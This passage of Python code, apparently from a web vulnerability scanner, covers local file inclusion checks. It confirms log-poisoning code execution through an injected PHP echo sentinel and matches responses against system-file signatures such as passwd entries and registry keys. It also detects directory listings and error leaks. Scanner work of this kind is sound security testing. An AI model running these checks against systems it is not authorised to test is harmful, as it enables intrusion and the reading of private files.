                        'evidence': f"UA 注入 PHP echo 哨兵 {self._LP_EXEC_SENTINEL} 后，经 {param} include {desc} 取回执行输出且不含源码 ⇒ 日志内容已被解析执行（log poisoning RCE）",
                        'diff_ratio': 0.6,
                        'file_read': True,
                        'log_poisoning': True,
                        'cmd_exec': True,
                    }
                if marker in tx:
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'文件包含-日志污染可达(LFI log poisoning)({desc})',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f"UA 注入唯一标记 {marker} 后，经 {param} 读 {desc} 取回内容含该标记 ⇒ 日志内容攻击者可控（log poisoning 前置实锤）",
                        'diff_ratio': 0.5,
                        'file_read': True,
                        'log_poisoning': True,
                    }
            except Exception:  # noqa: BLE001
                continue
        return None

    async def _is_file_param(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> bool:
        file_indicators = ['file', 'path', 'page', 'view', 'include', 'template', 'load', 'read', 'cat', 'dir', 'doc']
        if any(ind in param.lower() for ind in file_indicators):
            return True

        try:
            test_payload = "test.txt"
            test_url = build_attack_url(url, param, test_payload, parsed_query)
            resp = await async_get(test_url, session=session, timeout=5, no_retry=True)

            if isinstance(resp, tuple):
                text = resp[1]
                status = resp[0]
            else:
                text = await resp.text()
                status = resp.status

            if status in (404, 403) or "not found" in text.lower():
                return True
        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")

        return True

    def _is_file_included(self, text: str, payload: str = "") -> bool:
        _clean = self.strip_payload_reflection(text, payload) if payload else text
        for indicator in self.FILE_INCLUDE_INDICATORS:
            if indicator in _clean:
                return True
        return False

    def _is_strong_system_evidence(self, text: str) -> bool:
        """A6 读取证明：响应含强系统文件特征（只有真实读到系统文件才会出现），
        才认定实锤（lfi_verified），避免把普通字符串回显误判为高危。
        """
        STRONG = [
            'root:x:0:0:', 'daemon:x:1:1:', 'bin:x:2:2:', 'nobody:x:65534:',
            'mysql:x:', 'postgres:x:', '[boot loader]', '[operating systems]',
            '[extensions]', 'HKEY_LOCAL_MACHINE', '[Unit]', '[Service]', '[Install]',
        ]
        return any(s in text for s in STRONG)

    def _is_error_disclosure(self, text: str) -> bool:
        """A6 报错泄露降级：响应是框架/语言错误信息（而非文件内容）时，
        只能证明路径遍历存在，不能证明读到文件内容，降级 Medium。
        """
        ERROR_PATTERNS = [
            'failed to open stream', 'no such file or directory',
            'open_basedir', 'fatal error:', 'traceback',
            'filenotfounderror', 'permission denied', 'include(',
            'java.io.filenotfoundexception', 'system.io.filenotfoundexception',
        ]
        low = text.lower()
        return any(p in low for p in ERROR_PATTERNS)

    def _is_base64_content(self, text: str) -> bool:
        base64_pattern = r'^[A-Za-z0-9+/=]+$'
        lines = text.split('\n')
        base64_lines = 0
        for line in lines:
            line = line.strip()
            if len(line) > 20 and re.match(base64_pattern, line):
                base64_lines += 1
                if base64_lines > 3:
                    return True
        return False

    def _has_directory_listing(self, text: str, payload: str = "") -> bool:
        """两档信号制（2026-11-29）：强信号单独成立；弱信号需 payload 锚点组合。

        payload 锚点语义：自动索引页会把当前目录名（即注入的路径 payload 片段）
        写进 <h1>Index of /xxx</h1> 或标题——锚点随 payload 变化才证明这是
        跟随注入值的动态列表；静态 SPA 的固定导航锚点（#/login 等）不满足。
        """
        low = (text or "")
        for pattern in self.DIRECTORY_LISTING_STRONG_PATTERNS:
            if re.search(pattern, low, re.I):
                return True
        if payload:
            frag = payload.rstrip("/").split("/")[-1]
            if frag and len(frag) >= 3:
                anchor_rx = (
                    r'(?:<title>[^<]*|<h1[^>]*>[^<]*)'
                    + re.escape(frag)
                )
                if re.search(anchor_rx, low, re.I):
                    for pattern in self.DIRECTORY_LISTING_WEAK_PATTERNS:
                        if re.search(pattern, low, re.I):
                            return True
        return False

    def _extract_file_evidence(self, text: str, payload: str) -> str:
        # 2026-11-12 (phpinfo family amplifier): Evidence must not reference the indicator lines in the payload reflection string.
        text = self.strip_payload_reflection(text, payload) if payload else text
        for indicator in self.FILE_INCLUDE_INDICATORS:
            if indicator in text:
                lines = text.split('\n')
                for line in lines:
                    if indicator in line:
                        return line[:200]
        return text[:200]

    def _extract_dir_listing(self, text: str) -> str:
        links = re.findall(r'<a href="([^"]+)"', text)
        if links:
            return f"发现 {len(links)} 个目录项: {', '.join(links[:10])}"
        files = re.findall(r'([a-zA-Z0-9._-]+)\s+\d{4}-\d{2}-\d{2}', text)
        if files:
            return f"发现 {len(files)} 个文件: {', '.join(files[:10])}"
        return "目录列表已开启"


